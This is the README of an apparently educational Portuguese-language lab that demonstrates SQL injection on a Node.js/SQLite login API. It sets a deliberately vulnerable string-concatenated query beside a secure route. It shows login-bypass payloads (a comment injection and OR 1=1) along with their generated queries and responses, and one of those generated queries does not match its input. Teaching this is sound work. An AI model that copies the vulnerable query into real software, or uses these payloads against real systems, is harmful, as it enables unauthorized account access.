# 🧨 SQL Injection Demo — Node.js + SQLite

Este projeto é um laboratório didático para demonstrar SQL Injection em uma API Node.js usando Express e SQLite nativo (node:sqlite), comparando uma rota vulnerável com uma rota segura.

#### ⚠️ Atenção: este projeto é apenas para fins educacionais (AppSec / OWASP).

🚀 Tecnologias

- Node.js 24+

- Express

- SQLite (DatabaseSync)

- API REST

- client.http (VSCode REST Client)

</br>

# 📂 Estrutura do projeto
```
src/
 ├─ db.ts
 └─ server.ts
client.http
README.md
```

### 🗄️ Banco de dados

Banco em memória (:memory:) com usuários padrão:
```
name  | password
----------------
Pedro |	1234
Ana	  | 1010

```

### 🔓 Rota Vulnerável

- Endpoint
POST /login-vulnerable

Implementação (vulnerável)
const query =
  `SELECT * FROM users WHERE name = '${name}' AND password = '${password}'`


➡️ A query é montada via concatenação de string, permitindo SQL Injection.

❌ Login normal (credenciais corretas)
POST http://localhost:3000/login-vulnerable
Content-Type: application/json

{
  "name": "Pedro",
  "password": "1234"
}


Response

{
  "message": "Login successful!",
  "data": { id: 1, name: 'Pedro', password: '1234' }
}

### 💣 SQL Injection — Bypass de Login

```
POST http://localhost:3000/login-vulnerable
Content-Type: application/json

{
  "name": "Pedro' --",
  "password": "qualquercoisa"
}

```
- Query gerada no backend

``` sql
SELECT * FROM users WHERE name = 'Pedro' -- AND password = 'qualquercoisa'
```

➡️ O trecho do password é comentado.

✅ Response (login bypassado)
```
{
  "message": "Login successful!",
  "data": { id: 1, name: 'Pedro', password: '1234' }
}
```



🚨 Senha ignorada — falha crítica de autenticação

### 💥 SQL Injection — Bypass Total (OR 1=1)
```
POST http://localhost:3000/login-vulnerable
Content-Type: application/json

{
  "name": "' OR 1=1 --",
  "password": "x"
}

```

#### Query gerada: 
``` sql
SELECT * FROM users WHERE name = 'Pedro' OR 1=1 --'AND password = 'x'
```
#### Response
```
{
  "message": "Login successful!",
  "data": { id: 1, name: 'Pedro', password: '1234' }
}
```

---

## ✅ Login válido

```
POST http://localhost:3000/login-secure
Content-Type: application/json

{
  "name": "Pedro",
  "password": "1234"
}
```

#### Response
```

{
  "message": "Login successful",
  "user": {
    "id": 1,
    "name": "Pedro"
  }
}
```

## ❌ Tentativa de SQL Injection (falha)
```
POST http://localhost:3000/login-secure
Content-Type: application/json

{
  "name": "' OR 1=1 --",
  "password": "x"
}
```

#### Response
```
{
  "error": "Invalid credentials"
}
```